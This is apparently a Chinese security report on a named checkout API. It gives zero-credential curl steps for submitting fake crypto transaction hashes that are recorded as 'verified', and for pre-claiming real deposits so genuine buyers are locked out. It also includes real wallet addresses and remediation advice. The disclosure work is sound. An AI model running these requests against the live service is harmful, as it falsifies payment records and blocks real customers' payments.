# siren.cam POST /api/checkout/notify-sent：SOL/ETH/LTC/TRON 四币种分支缺失链上存在性校验（BTC 为唯一有核对的对照）

> 同站条目边界（别合并，各自主张不同）：
> - **kb#893**：同端点的**访问控制**——零鉴权跨订单覆盖 `claimedTxid`（IDOR 写）；
> - **kb#956**：同端点的**错误文案信息泄露**——已认领 txid 的 400 回显占用方 orderId（txid → orderId oracle）；
> - **kb#877**：`/api/feed` + `/api/checkout/status` 零鉴权读他人订单凭据（本条的下游消费端）；
> - **本条**：同端点的**业务校验缺失**——链上存在性核对只覆盖 BTC，SOL/ETH/LTC/TRON 四分支对不存在的 txid 也宣称 verified on blockchain 并把伪值持久化；同时 per-coin 格式归一化缺失（真实 SOL base58 / 带 0x 的 ETH 被拒）。

## 一、前置条件
- 零账号、零 Cookie、零 Authorization、零 Referer；公网可达即可。
- 站点仅接受 HTTP/1.1，TLS 握手挑剔：`curl --http1.1 --tlsv1.2 --tls-max 1.2`（TLS1.3 会被异常中断，表现为 `HTTP=000`）。
- 建单限流约 ≥10s/单（429 `Too many order requests`）；notify-sent 侧连投触发 429 `Too many deposit claims`，冷却 60~120s。
- 直连更稳（`--noproxy '*'`）；若走中间代理需确认未被边缘层改写，否则易得假阴性。

## 二、复现步骤（全部零凭据）

### 0) 逐币种建单，拿 orderId + 商户收款地址（不属于漏洞点，只为构造对象）
```bash
H=https://<target>
for C in SOL ETH LTC BTC TRON; do
  curl -sS -k --http1.1 --tlsv1.2 --tls-max 1.2 --noproxy '*' -X POST "$H/api/checkout" \
    -H 'Content-Type: application/json' \
    --data-binary "{\"tierId\":\"tier-10\",\"productName\":\"t\",\"quantity\":1,\"totalAmount\":4.99,\"paymentMethod\":\"crypto\",\"coin\":\"$C\"}"
  sleep 12
done
```
实测回显形态（五币共用同一批商户收款地址；SOL 地址只在该币种首次建单时下发）：
```
coin=SOL  → 200 {"success":true,"orderId":"ord_yy1ar1j","wallet":{"coin":"SOL","address":"4EgEjGda7obH7yq9dCgYNmpgDbVrP66wV8vGiBdGJfCd"},"lockedCoinAmount":"0.05781 SOL"}
coin=ETH  → 200 {"orderId":"ord_r5a5e6q","address":"0xB2C9b5584ade20899c91c31A0F4F3879D90d8B4E","lockedCoinAmount":"0.002350 ETH"}
coin=LTC  → 200 {"orderId":"ord_57wpbfh","address":"ltc1qj6x5v9m2sgd73uy9jgxg3g8p6tfs00qgp5nn6n","lockedCoinAmount":"0.097195 LTC"}
coin=BTC  → 200 {"orderId":"ord_i2wf79s","address":"bc1q9l3frfszwnetxm9dxu3vps2ywfmxukhq5xx2ht","lockedCoinAmount":"0.00006658 BTC"}
coin=TRON → 200 {"orderId":"ord_98px8tx","address":"TXgwag9vQyv5L6kPUXaJ2afZ4CX3yWtgy6","lockedCoinAmount":"4.99 USDT (TRC20)"}
```

### 1) 核心判据：同一手法投给各币种，看是否走链上查询
```bash
# 提交一条链上根本不存在的随机 64-hex
curl -sS -k --http1.1 --tlsv1.2 --tls-max 1.2 --noproxy '*' -X POST "$H/api/checkout/notify-sent" \
  -H 'Content-Type: application/json' \
  --data-binary '{"orderId":"<OID>","coin":"<该单币种>","txHash":"<任意不存在的64位hex>"}'
```

| 币种 | 实测响应 | 结论 |
|---|---|---|
| BTC | `400 {"success":false,"error":"Transaction hash was not found on the Bitcoin network. Please wait for your wallet to broadcast the transaction."}` | **有**真实链上查询（对照组） |
| SOL | `200 {"success":true,"message":"Deposit claim recorded and verified on blockchain."}` | 无链上核对 |
| ETH | 同上 200 | 无链上核对 |
| LTC | 同上 200 | 无链上核对 |
| TRON（USDT-TRC20） | 同上 200 | 无链上核对 |

### 2) 回读确认伪值已持久化
```bash
curl -sS -k --http1.1 "$H/api/checkout/status?orderId=<OID>"
# → 200 {"status":"awaiting_deposit","isPaid":false,
#        "claimedTxid":"<你投的伪值>","verificationToken":null,"credentials":null}
```
对照 BTC 单：`claimedTxid` 仍为 `null`（校验失败不落库）⇒ 差分坐实「真的查了链」与「没查链」两种分支。

### 3) per-coin 格式归一化缺失（同源的校验缺口）
```bash
# SOL 单 + 真实 88 字符 base58 签名
{"orderId":"<SOL单>","coin":"SOL","txHash":"8RyQ1jpjLxoxV8Hw6qnTNAgCSzL4JitaBnKwt8oQKcn1zAU6PptV11vqGQt3sVvVzGECZdTv5ab74c4b3bEGioc7"}
# → 400 {"success":false,"error":"Invalid transaction hash format. Must be a 64-character hexadecimal hash."}

# ETH 单 + 真实主网交易（带 0x 前缀）
{"orderId":"<ETH单>","coin":"ETH","txHash":"0x5c504ed432cb51138bcf09aa5e8a410dd4a1e204ef84bfed1be16dfba1b22060"}
# → 400 同一格式错误文案；去掉 0x 前缀后再投 → 200 success
```
⇒ 校验是全局裸 64-hex，不认币种原生长度/前缀：**真实 SOL 付款与带 0x 的 ETH 付款在应用层无法认领**。

### 4) 合成 hash 黑名单仍在，且对四币种同样生效
```bash
{"orderId":"<SOL单>","coin":"SOL","txHash":"0000000000000000000000000000000000000000000000000000000000000000"}
# → 400 {"success":false,"error":"Rejected dummy / synthetic transaction hash."}
```

### 5) 分支取自订单落库币种，而非请求体（定性用）
```bash
# BTC 单 ord_i2wf79s + body coin="SOL" + 随机 64-hex
# → 仍返回 BTC 分支文案 "not found on the Bitcoin network"，claimedTxid 保持 null
# LTC 单 ord_57wpbfh + body coin="BTC" + 随机 64-hex
# → 200 success（走 LTC 分支）
```
⇒ 服务端只读 `orderId` 与 `txHash`，body 的 `coin` 被丢弃，币种分支由订单落库值决定（与 kb#893 的 SQL 绑定 oracle 结论一致）。

### 6) 认领台账跨币种全局唯一（副作用：可抢先锁死真实入账）
```bash
# 把已在 LTC 单认领过的 txid 投给 TRON 单
{"orderId":"<TRON单>","coin":"TRON","txHash":"7fa41b4df5fe9ebd535ca96fa57724d8188f0cce1d6f957ab9fac8a4a77db002"}
# → 400 {"success":false,"error":"This transaction hash has already been claimed for order #ord_57wpbfh. Reused hashes are strictly rejected."}
```
⇒ 台账独占 + 四币种零成本可认领 ⇒ **匿名者可用一笔免费订单抢先认领任一笔打给商户共享地址的真实入账，真实买家随后被 400 拒绝且无自助解除途径**（业务可用性反向受损）。顺带复现 kb#956 的 txid → orderId 反查。

## 三、判据（差分三条全中才成立）
1. 同一「链上不存在的随机 64-hex」：BTC（或任一有真查询的币种）→ 400 not found，其余币种 → 200 verified on blockchain；
2. `/api/checkout/status` 回读：200 分支的 `claimedTxid` 逐字节等于所投伪值，400 分支仍为 `null`；
3. 影响上限校验：连续轮询（3 轮 × ~20s）`isPaid` 恒为 `false`、`credentials` 恒为 `null` ⇒ 不是支付绕过，只是「链上已验证」结论可伪造。

证伪条件：四币种对不存在的 txid 也返回 `not found on <chain> network` 类拒绝；或 88 字符 base58 / 0x 前缀 txid 被正常接受并走链上查询。

## 四、影响与定级
- **不是获卡链**：`isPaid` 由另一套独立状态机核对，伪 claimedTxid 不推进发卡（实测四单恒 `awaiting_deposit`）。
- **成立的是两件事**：① 服务端把「链上验证结论」变成可被任意匿名伪造的字符串（虚假验证回执，可误导运营/客服/对账）；② per-coin 格式与存在性校验双向缺失，导致合法付款（SOL base58、带 0x 的 ETH）无法认领 + 他人可抢先锁死真实入账。
- 定 **high**：服务端业务校验缺失（缺 per-coin 链上查询 + 缺 per-coin 格式归一化），影响面是支付确认链路的完整性与可用性，而非直接取卡。若站点后续把该字段并入自动发卡判定，则升级为支付绕过。

## 五、修复建议
1. 每个币种实现各自的链上查询（SOL/RPC、ETH 浏览器 API、LTC、TRON/TronGrid），统一在落库前做存在性 + 收款地址 + 金额 + 时间窗核对；
2. 格式校验按币种：SOL base58 签名（87~88 字符）、ETH 0x + 64 hex、TRON 64 hex、BTC 64 hex；校验前先归一化（去 0x、统一大小写）；
3. 认领不再全局独占：以 `(txid, orderId)` 归属校验 + 允许核对通过后由真实付款人主张；对已占用提供申诉/自助解除；
4. `notify-sent` 全程要求会话与订单归属（参见 kb#893），错误文案泛化（参见 kb#956）。